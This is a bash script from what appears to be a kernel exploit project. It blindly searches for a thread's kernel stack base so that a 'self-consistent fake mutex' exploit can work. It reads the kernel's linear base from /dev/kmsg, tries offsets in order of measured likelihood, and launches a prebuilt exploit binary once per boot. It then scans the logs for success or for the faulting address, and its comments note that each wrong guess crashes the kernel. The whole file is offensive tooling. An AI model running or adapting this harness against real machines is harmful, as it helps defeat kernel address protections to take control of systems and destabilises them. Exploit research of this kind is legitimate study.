#!/bin/bash
# Blind-search T's kernel stack base and test the self-consistent fake mutex.
#
# Why this can work without an OOPS leak:
#   stack = linear_base + offset, where linear_base comes from the kernel's own
#   "memory  :" line (readable via /dev/kmsg as root) and the offset is highly
#   predictable for a given binary (measured across boots: identical or within a
#   couple of 16 KiB steps -- see notes/ROUND31-STACK-OFFSET-DETERMINISTIC.md).
#
# Each candidate costs one boot, because a wrong guess faults and leaves a stuck
# thread behind (RCU stall), so the search must be cheap per attempt and ordered
# by likelihood.
#
# Usage: blind-stack.sh <candidate-count>
set -u
cd "$(dirname "$0")/../.." || exit 1

COUNT="${1:-6}"
# Most likely offsets first, from the measured distribution.
OFFSETS="0x776f0000 0x776f4000 0x776f8000 0x776f2000 0x776f6000 0x77760000"

i=0
for off in $OFFSETS; do
    i=$((i + 1))
    [ "$i" -gt "$COUNT" ] && break

    name="blind-$i"
    log="work/logs/$name.log"
    rm -f "$log"

    for _ in $(seq 1 30); do
        ss -tln 2>/dev/null | grep -q ':1247 ' || break
        sleep 1
    done

    # Boot once just to learn this boot's linear base, then run the real attempt
    # with the candidate address.  Doing it in one boot would need the address
    # before the program starts, which we cannot know -- so pass it via glargs
    # is not possible either.  Instead: the program itself reads the base from
    # /dev/kmsg, so we only need to give it the OFFSET.
    echo "[bs] attempt $i offset=$off"
    timeout 400 bash scripts/run-exploit.sh exploit/build/selfmutex "$name" 380 \
        "off:$off" >"work/logs/$name.out" 2>&1 || true

    if grep -aq "COMPLETED WITHOUT FAULT" "$log" 2>/dev/null; then
        echo "[bs] *** WALK COMPLETED with offset $off ***"
        exit 0
    fi
    fault=$(grep -aoE "at virtual address [0-9a-f]+" "$log" 2>/dev/null | head -1)
    echo "[bs]   -> ${fault:-no fault}"
done

echo "[bs] no success in $COUNT attempts"
exit 1
